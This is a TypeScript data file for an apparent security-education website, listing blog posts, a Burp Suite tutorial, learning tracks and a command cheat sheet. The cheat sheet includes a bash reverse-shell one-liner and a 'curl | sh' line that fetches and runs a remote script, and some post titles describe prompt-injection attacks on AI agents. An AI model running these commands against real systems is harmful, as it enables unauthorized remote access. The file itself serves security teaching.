import { POST_BODIES } from './postBodies'

export type Category = 'news' | 'ai' | 'writeups' | 'study' | 'teach'

export type Block =
  | { t: 'p'; v: string }
  | { t: 'h'; v: string }
  | { t: 'code'; lang: string; v: string }
  | { t: 'note'; kind: 'tip' | 'warn'; v: string }

export type Post = {
  slug: string
  title: string
  excerpt: string
  category: Category
  tags: string[]
  author: string
  date: string
  read: number
  img: string
  difficulty?: 'Beginner' | 'Intermediate' | 'Advanced'
  severity?: 'Critical' | 'High' | 'Medium' | 'Low'
  cvss?: number
  bounty?: string
  target?: string
  featured?: boolean
  body?: Block[]
}

export const img = (id: string, w = 1200, h = 700) =>
  `https://images.unsplash.com/photo-${id}?w=${w}&h=${h}&fit=crop&auto=format`

export const CATEGORIES: Record<Category, { label: string; code: string; color: string; blurb: string }> = {
  news: { label: 'Cyber News', code: 'NEWS', color: 'text-cyan', blurb: 'Breaches, CVEs, and threat intel.' },
  ai: { label: 'AI & Security', code: 'AI', color: 'text-amber', blurb: 'LLM attacks, model security, AI tooling.' },
  writeups: { label: 'Bug Hunt Writeups', code: 'BUG', color: 'text-crit', blurb: 'Real bounty reports, step by step.' },
  study: { label: 'Study Materials', code: 'STUDY', color: 'text-neon', blurb: 'Cheat sheets, notes, and cert prep.' },
  teach: { label: 'Teach & Tutorials', code: 'TEACH', color: 'text-fg', blurb: 'Hands-on guides from the community.' },
}

const burpBody: Block[] = [
  { t: 'p', v: 'Burp Suite is the Swiss army knife of web application testing. In this guide we set up the proxy, intercept our first request, and walk through Repeater, Intruder, and the Decoder, then use them on a practice lab.' },
  { t: 'h', v: 'Setting up the proxy' },
  { t: 'p', v: 'Burp listens on 127.0.0.1:8080 by default. Point your browser (or the built-in Chromium) at it, then install the Burp CA certificate so HTTPS traffic can be decrypted.' },
  { t: 'code', lang: 'bash', v: '# Export the CA and trust it (Linux)\ncurl -s http://burp/cert -x 127.0.0.1:8080 -o burp.der\nopenssl x509 -inform der -in burp.der -out burp.crt\nsudo cp burp.crt /usr/local/share/ca-certificates/\nsudo update-ca-certificates' },
  { t: 'note', kind: 'tip', v: 'Use scope rules (Target → Scope) so you only see the traffic that matters. It keeps HTTP history readable.' },
  { t: 'h', v: 'Repeater: your best friend' },
  { t: 'p', v: 'Send any request to Repeater with Ctrl+R. Change parameters, headers, or the method and resend them as many times as you like. This is where IDORs and logic bugs show up.' },
  { t: 'code', lang: 'http', v: 'GET /api/v2/invoices/10432 HTTP/2\nHost: shop.target.tld\nCookie: session=eyJhbGciOi...\n\n# change 10432 → 10431 and watch the response' },
  { t: 'h', v: 'Intruder for fuzzing' },
  { t: 'p', v: 'Mark payload positions with § and choose an attack type. Sniper works for a single parameter. Cluster bomb tries every combination across several parameters.' },
  { t: 'note', kind: 'warn', v: 'Only test systems you are authorized to test. Respect program rate limits. Community Edition throttles Intruder on purpose.' },
  { t: 'h', v: 'Wrapping up' },
  { t: 'p', v: 'Master Proxy, Repeater, and Intruder and you have covered 80% of daily web testing. Next, try the Collaborator client to find out-of-band vulnerabilities.' },
]

const RAW_POSTS: Post[] = [
  { slug: 'claude-mythos-cybersecurity-pentest', title: 'Claude Mythos in Cybersecurity & Pentesting: Project Glasswing to Automated Chains', excerpt: 'How Anthropic’s Mythos-class models transformed zero-day discovery, stripped-binary reversing, and gated AppSec workflows.', category: 'ai', tags: ['claude-mythos', 'ai-pentest', 'project-glasswing', 'zero-day'], author: 'Dr. Lena Voss', date: '2026-11-28', read: 10, img: '1677442136019-21780ecad995' },
  { slug: 'local-ai-hardware-2026-gpu-spark-amd-mac', title: '2026 Local AI Hardware: NVIDIA RTX PRO 6000 & DGX Spark vs AMD Strix Halo & Mac Ultra', excerpt: 'VRAM vs bandwidth vs unified memory: comparing Blackwell GPUs, DGX Spark (GB10), Radeon AI PRO R9700 / Ryzen AI Max+ 395, and Mac Studio Ultra.', category: 'ai', tags: ['local-ai', 'dgx-spark', 'blackwell', 'amd', 'mac-ultra'], author: 'Threat Desk', date: '2026-11-27', read: 13, img: '1518770660439-4636190af475' },
  { slug: 'php-webshell-bug-and-impact', title: 'PHP Web Shell Bugs: How One Upload Bypass Becomes Full Server Takeover', excerpt: 'Anatomy of a PHP shell RCE flaw — extension & MIME bypasses, real-world blast radius, safe PoCs, and blue-team detection.', category: 'writeups', tags: ['phpshell', 'rce', 'file-upload', 'php'], author: 'k4rim', date: '2026-11-25', read: 11, img: '1555949963-aa79dcee981c', severity: 'Critical', cvss: 9.8, bounty: '$8,500', target: 'CMS File Manager' },
  { slug: 'burp-suite-tutorial', title: 'Burp Suite Tutorial: From Zero to Your First Bug', excerpt: 'Proxy setup, Repeater, Intruder, and the workflow real hunters use every day.', category: 'teach', tags: ['burp', 'web', 'proxy'], author: 'Mira Okafor', date: '2026-09-27', read: 14, img: '1550751827-4bd374c3f58b', difficulty: 'Beginner', featured: true, body: burpBody },
  { slug: 'idor-invoice-takeover', title: 'IDOR in Invoice API Leaked 2.1M Customer Records', excerpt: 'A sequential ID, a missing ownership check, and a $7,500 payout.', category: 'writeups', tags: ['idor', 'api', 'bola'], author: 'k4rim', date: '2026-09-24', read: 9, img: '1555949963-aa79dcee981c', severity: 'Critical', cvss: 9.1, bounty: '$7,500', target: 'E-commerce API' },
  { slug: 'prompt-injection-agents', title: 'Indirect Prompt Injection Is Hijacking AI Agents', excerpt: 'How poisoned web pages turn tool-using LLM agents into data exfiltration pipes.', category: 'ai', tags: ['llm', 'prompt-injection', 'agents'], author: 'Dr. Lena Voss', date: '2026-09-22', read: 11, img: '1677442136019-21780ecad995' },
  { slug: 'cve-2026-edge-vpn', title: 'Pre-auth RCE in Edge VPN Appliances Exploited in the Wild', excerpt: 'CISA adds the flaw to KEV as mass scanning begins. Patch now.', category: 'news', tags: ['cve', 'rce', 'vpn'], author: 'Threat Desk', date: '2026-09-29', read: 5, img: '1558494949-ef010cbdcc31', severity: 'Critical', cvss: 9.8 },
  { slug: 'ssrf-cloud-metadata', title: 'SSRF to AWS Keys via a PDF Renderer', excerpt: 'An HTML-to-PDF feature fetched 169.254.169.254 for us. Here is the chain.', category: 'writeups', tags: ['ssrf', 'cloud', 'aws'], author: 'nullbyte_ana', date: '2026-09-19', read: 12, img: '1518770660439-4636190af475', severity: 'High', cvss: 8.6, bounty: '$5,000', target: 'SaaS Reporting' },
  { slug: 'oscp-cheatsheet', title: 'OSCP+ Enumeration Cheat Sheet (2026 Edition)', excerpt: 'Every nmap, smb, ldap, and web enum command in one printable page.', category: 'study', tags: ['oscp', 'enum', 'cheatsheet'], author: 'Mira Okafor', date: '2026-09-17', read: 18, img: '1526374965328-7f61d4dc18c5', difficulty: 'Intermediate' },
  { slug: 'llm-model-theft', title: 'Model Extraction Attacks: Stealing an LLM One Query at a Time', excerpt: 'Distillation-as-attack, watermarking, and what defenders can actually do.', category: 'ai', tags: ['ml-security', 'extraction'], author: 'Dr. Lena Voss', date: '2026-09-14', read: 10, img: '1535223289827-42f1e9919769' },
  { slug: 'xss-csp-bypass', title: 'Stored XSS With a CSP Bypass via JSONP Endpoint', excerpt: 'The CSP looked strict until we found a whitelisted callback.', category: 'writeups', tags: ['xss', 'csp'], author: 'k4rim', date: '2026-09-11', read: 8, img: '1504639725590-34d0984388bd', severity: 'Medium', cvss: 6.4, bounty: '$1,200', target: 'Social Platform' },
  { slug: 'ransomware-healthcare', title: 'Ransomware Crew Hits 14 Hospitals Through a Supplier Portal', excerpt: 'Third-party access remains the soft underbelly of healthcare.', category: 'news', tags: ['ransomware', 'supply-chain'], author: 'Threat Desk', date: '2026-09-26', read: 6, img: '1563986768609-322da13575f3' },
  { slug: 'linux-privesc-notes', title: 'Linux Privilege Escalation: Field Notes', excerpt: 'SUID, capabilities, cron, PATH hijacks, with examples you can run in a lab.', category: 'study', tags: ['linux', 'privesc'], author: 'nullbyte_ana', date: '2026-09-08', read: 16, img: '1517694712202-14dd9538aa97', difficulty: 'Intermediate' },
  { slug: 'teach-ctf-classroom', title: 'How to Run a CTF in Your Classroom', excerpt: 'Challenge design, scoring, and keeping 30 students engaged for 3 hours.', category: 'teach', tags: ['ctf', 'education'], author: 'Prof. Sam Reyes', date: '2026-09-05', read: 7, img: '1488590528505-98d2b5aba04b', difficulty: 'Beginner' },
  { slug: 'ai-soc-copilots', title: 'Do AI SOC Copilots Actually Reduce Alert Fatigue?', excerpt: 'We benchmarked five AI triage assistants against 40k real alerts.', category: 'ai', tags: ['soc', 'blue-team'], author: 'Threat Desk', date: '2026-09-02', read: 9, img: '1461749280684-dccba630e2f6' },
]

export const POSTS: Post[] = RAW_POSTS.map(p => ({ ...p, body: p.body ?? POST_BODIES[p.slug] }))

export const TICKER = [
  'CVE-2026-41822 · Edge VPN pre-auth RCE · CVSS 9.8',
  'KEV +3 entries today',
  'LLM jailbreak dataset leak: 1.2M prompts',
  'Chrome 131 patches V8 type confusion (0-day)',
  'Ransomware: 14 hospitals affected via supplier portal',
  'OpenSSL 3.5.2 released · Low severity fixes',
  'New Bugcrowd record: $250k single payout',
]

export type Track = { id: string; title: string; level: string; progress: number; color: string; modules: { name: string; lessons: string[] }[] }

export const TRACKS: Track[] = [
  { id: 'web', title: 'Web App Hacking', level: 'Beginner → Advanced', progress: 64, color: '#39ff88', modules: [
    { name: '01 · HTTP & Browsers', lessons: ['Requests, cookies, sessions', 'Same-origin policy', 'Intro to Burp Suite'] },
    { name: '02 · Injection', lessons: ['SQLi fundamentals', 'Command injection', 'SSTI'] },
    { name: '03 · Access Control', lessons: ['IDOR / BOLA', 'JWT attacks', 'OAuth misconfigs'] },
  ] },
  { id: 'ai', title: 'AI Red Teaming', level: 'Intermediate', progress: 28, color: '#ffb547', modules: [
    { name: '01 · LLM Basics', lessons: ['Tokens & context', 'System prompts', 'Tool calling'] },
    { name: '02 · Attacks', lessons: ['Prompt injection', 'Data poisoning', 'Model extraction'] },
  ] },
  { id: 'net', title: 'Network & AD Pentest', level: 'Intermediate', progress: 41, color: '#37d6ff', modules: [
    { name: '01 · Recon', lessons: ['nmap mastery', 'SMB & LDAP enum'] },
    { name: '02 · Active Directory', lessons: ['Kerberoasting', 'BloodHound paths', 'NTLM relay'] },
  ] },
]

export const CHEATS = [
  { title: 'nmap', cmd: 'nmap -sC -sV -p- -T4 10.10.10.5' },
  { title: 'ffuf', cmd: 'ffuf -u https://t.tld/FUZZ -w raft.txt -mc 200,301' },
  { title: 'sqlmap', cmd: "sqlmap -r req.txt --batch --level 3" },
  { title: 'hashcat', cmd: 'hashcat -m 1000 ntlm.txt rockyou.txt' },
  { title: 'reverse shell', cmd: 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1' },
  { title: 'linpeas', cmd: 'curl -L linpeas.sh | sh' },
]

export const SESSIONS = [
  { date: 'OCT 08', title: 'Live: Hunting IDORs in GraphQL', host: 'k4rim', seats: 120, mode: 'Livestream' },
  { date: 'OCT 15', title: 'Workshop: Build a Prompt-Injection Lab', host: 'Dr. Lena Voss', seats: 40, mode: 'Hands-on' },
  { date: 'OCT 22', title: 'Office Hours: OSCP+ Q&A', host: 'Mira Okafor', seats: 200, mode: 'AMA' },
  { date: 'NOV 02', title: 'Teacher Kit: Security 101 for High Schools', host: 'Prof. Sam Reyes', seats: 60, mode: 'Educators' },
]
